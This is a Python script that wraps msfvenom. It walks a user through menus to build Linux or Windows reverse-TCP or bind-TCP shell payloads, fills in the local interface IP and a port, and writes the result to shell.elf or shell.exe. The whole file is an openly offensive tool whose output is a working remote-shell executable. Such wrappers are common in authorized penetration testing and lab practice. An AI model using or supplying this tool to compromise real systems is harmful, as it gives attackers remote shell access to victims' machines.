#!/bin/python3
"""Interactive msfvenom wrapper for Linux and Windows shell payloads."""

import argparse
import os
import socket
import struct
import platform
import sys
import subprocess

__version__ = "0.1.0"

SHELL_REVERSE_TCP = "shell_reverse_tcp"
SHELL_BIND_TCP = "shell_bind_tcp"


def user_choice(options, prompt):
    """Return a zero-based menu index or the number entered for a numeric prompt."""
    is_range = isinstance(options, range)
    max_num = options.stop if is_range else len(options)
    while True:
        if not is_range:
            for index, item in enumerate(options, start=1):
                print(f"{index}: {item}")
        try:
            user_input = int(input(prompt))
            if not 1 <= user_input <= max_num:
                raise ValueError("User input out of range")
            return user_input if is_range else user_input - 1
        except EOFError:
            sys.exit("Input closed.")
        except KeyboardInterrupt:
            print("\nCancelled.", file=sys.stderr)
            sys.exit(130)
        except ValueError:
            # Keep prompting until the user enters a valid menu number.
            print(f"Input not ok! Try entering a number from 1-{max_num}")

def get_ip(interface):
    """Return the IPv4 address for a network interface, or None if unavailable.

    Uses an ioctl call (`SIOCGIFADDR`) to query the interface address on Linux.
    """
    import fcntl

    # Create a UDP socket for the ioctl query (no data is sent).
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # Pack the interface name into the struct expected by ioctl.
    iface = struct.pack("256s", interface.encode()[:15])
    try:
        # 0x8915 is SIOCGIFADDR, which returns the interface's address.
        result = fcntl.ioctl(s.fileno(), 0x8915, iface)
        # The IPv4 address is stored in bytes 20-24 of the returned structure.
        return socket.inet_ntoa(result[20:24])
    except OSError:
        # Interface exists but has no IPv4 address (or address lookup failed).
        return None
    finally:
        s.close()


def main():
    parser = argparse.ArgumentParser(
        description="Run Remote Shell Generator interactively.",
        allow_abbrev=False,
    )
    parser.add_argument("--version", action="version", version=f"%(prog)s {__version__}")
    parser.parse_args()

    if platform.system() != "Linux":
        sys.exit("This script only runs on Linux.")

    try:
        result = subprocess.run(
            ["msfvenom", "--version"],
            capture_output=True,
            text=True,
            timeout=5
        )
    except FileNotFoundError:
        print("msfvenom is NOT installed")
        sys.exit(1)
    except subprocess.TimeoutExpired:
        print("Command timed out")
        sys.exit(1)

    # Step 1: Choose target operating system.
    options = ["linux", "windows"]
    choice = user_choice(options, "Enter your choice: ")
    operating_system = options[choice]+"/"

    # Step 2: Choose target architecture if linux is used, otherwise Windows CMD is used.
    if operating_system == "linux/":
        options = ["x64", "x86"]
        choice = user_choice(options, "Enter your choice: ")
        architecture = options[choice]+"/"
    else:
        architecture = ""

    # Step 3: Choose payload type.
    options = [SHELL_REVERSE_TCP, SHELL_BIND_TCP]
    choice = user_choice(options, "Enter your choice: ")
    payload = options[choice]

    # Step 4: Choose the local/remote port used by the payload.
    options = range(1,65535)
    port = user_choice(options, "Enter your desired port: ")

    # Step 5: List available network interfaces and let the user pick one with an IPv4 address.
    all_options = os.listdir("/sys/class/net/")
    options = []
    for item in all_options:
        if get_ip(item):
            options.append(item)

    if not options:
        print("Error: no interface had an IP address")
        sys.exit(1)

    choice = user_choice(options, "Choose your interface: ")
    ip = get_ip(options[choice])

    # Step 6: Chosoe file format output based on operating system chosen
    if operating_system == "linux/":
        file_format = "elf"
    else:
        file_format = "exe"

    # Build the final msfvenom with the selected operating system, architecture, payload, host, and port and output file.

    print("Generating shell...")

    # Execute the command to generate the payload file.
    if payload == SHELL_REVERSE_TCP:
        command_debug = f"msfvenom -p {operating_system}{architecture}{payload} LHOST={ip} LPORT={port} -f {file_format} > shell.{file_format}"
        command = [
            "msfvenom",
            "-p", f"{operating_system}{architecture}{payload}",
            "LHOST=" + ip,
            "LPORT=" + str(port),
            "-f", file_format
        ]
    else:
        command_debug = f"msfvenom -p {operating_system}{architecture}{payload} LPORT={port} -f {file_format} > shell.{file_format}"
        command = [
            "msfvenom",
            "-p", f"{operating_system}{architecture}{payload}",
            "LPORT=" + str(port),
            "-f", file_format
    ]

    with open(f"shell.{file_format}", "wb") as output:
        subprocess.run(
            command,
            stdout=output,
            stderr=subprocess.PIPE,
            check=True
        )

    # Show the final command so the user can review or reuse it.
    print(command_debug)


if __name__ == "__main__":
    main()
